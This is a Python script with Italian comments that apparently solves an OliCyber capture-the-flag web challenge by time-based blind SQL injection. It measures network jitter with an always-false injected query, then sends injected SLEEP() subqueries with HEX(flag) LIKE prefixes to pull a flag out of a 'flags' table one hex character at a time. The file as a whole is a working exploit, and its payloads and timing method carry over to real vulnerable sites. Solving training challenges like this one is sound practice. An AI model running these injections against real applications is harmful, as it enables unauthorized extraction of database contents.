import injLib
from time import time

def network_latency(inj, tentativi=5):
    '''
    Invia query innocue e sempre false per misurare la latenza pura
    della rete e calcolare il picco massimo di lag (jitter).
    '''
    tempi = []
    
    for i in range(tentativi):
        t = time()
        # Invio una query volutamente FALSA e rapida. 
        # L'AND 1=0 assicura che il database scarti subito la riga.
        question = "1' AND 1=0='1" 
        inj.time(question)
        tempo_trascorso = time() - t
        tempi.append(tempo_trascorso)
        
    media = sum(tempi) / len(tempi)
    massimo = max(tempi)
    jitter = massimo - media
    
    print(f"[-] Latenza Media: {media:.3f}s")
    print(f"[-] Latenza Massima (Picco): {massimo:.3f}s")
    print(f"[-] Jitter (Instabilità): {jitter:.3f}s")
    
    return media, massimo


inj = injLib.Inj('http://web-17.challs.olicyber.it')

dictionary = '0123456789abcdef'     # All the hexes 
result = ''

tempoMedio, tempoMassimo = network_latency(inj)
sleep_time = max(0.5, tempoMassimo*2.5) # Dormo o mezzo secondo o due volte e mezzo il picco di lag
threshold = tempoMassimo + (sleep_time/2)  # Mi metto a metà strada tra il lag massimo di una query falsa e il tempo di arrivo previsto per una vera

print(f"Sleep Time: {sleep_time:.2f}\nSoglia: {threshold:.2f}")

while True:
    for c in dictionary:
        question = f"1' and (select SLEEP({sleep_time}) from flags where HEX(flag) LIKE '{result+c}%')='1"
        start = time()
        response, error = inj.time(question)
        elapsed = time() - start
        if elapsed  > threshold:
            result += c
            break
    else:
        break

print(bytes.fromhex(result).decode('utf-8'))